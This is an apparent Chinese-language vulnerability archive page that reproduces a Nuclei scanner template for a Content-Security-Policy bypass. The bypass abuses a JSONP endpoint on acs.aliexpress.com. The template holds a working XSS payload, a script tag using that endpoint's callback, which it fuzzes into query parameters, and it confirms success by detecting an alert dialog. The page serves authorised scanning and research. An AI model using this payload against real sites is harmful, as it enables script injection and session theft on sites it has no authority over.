---
title: 'aliexpress-acs-csp-bypass: Content-Security-Policy Bypass - AliExpress ACS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: aliexpress-acs-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/aliexpress-acs-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/wuU8hFcvuZerxFNRx1zTfx3LapUN7dUkFwZdNcoOYRVpFdeH8UGF-FYHyJaFyb04Du9TfriBFfUpoR7T9iyL6QA4eWM1hBRtkdZJ51XDrW4wmlakB15xnUw71A
references:
- https://s4e.io/tools/aliexpress-acs-content-security-policy-bypass-scanner
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# aliexpress-acs-csp-bypass: Content-Security-Policy Bypass - AliExpress ACS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wuU8hFcvuZerxFNRx1zTfx3LapUN7dUkFwZdNcoOYRVpFdeH8UGF-FYHyJaFyb04Du9TfriBFfUpoR7T9iyL6QA4eWM1hBRtkdZJ51XDrW4wmlakB15xnUw71A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：aliexpress-acs-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: aliexpress-acs-csp-bypass

info:
  name: Content-Security-Policy Bypass - AliExpress ACS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,aliexpress-acs,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "aliexpress.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: aliexpress_acs_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://acs.aliexpress.com/h5/mtop.aliexpress.address.shipto.division.get/1.0/?type=jsonp&dataType=jsonp&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "aliexpress_acs_csp_xss == true"
# digest: 4a0a004730450220676104d921a8f813601c25f9d93456551c614fbac96ba40312e19d1a5021d8e2022100e8b3d7a177c2e8ebbd107ea9f57ab6f410af5e60ca03c245798029866240a4f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aliexpress-acs-csp-bypass-content-security-policy-bypass-aliexpress-acs.yaml`](../../pocs/2025/2025_aliexpress-acs-csp-bypass-content-security-policy-bypass-aliexpress-acs.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/aliexpress-acs-csp-bypass.yaml
- https://s4e.io/tools/aliexpress-acs-content-security-policy-bypass-scanner
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
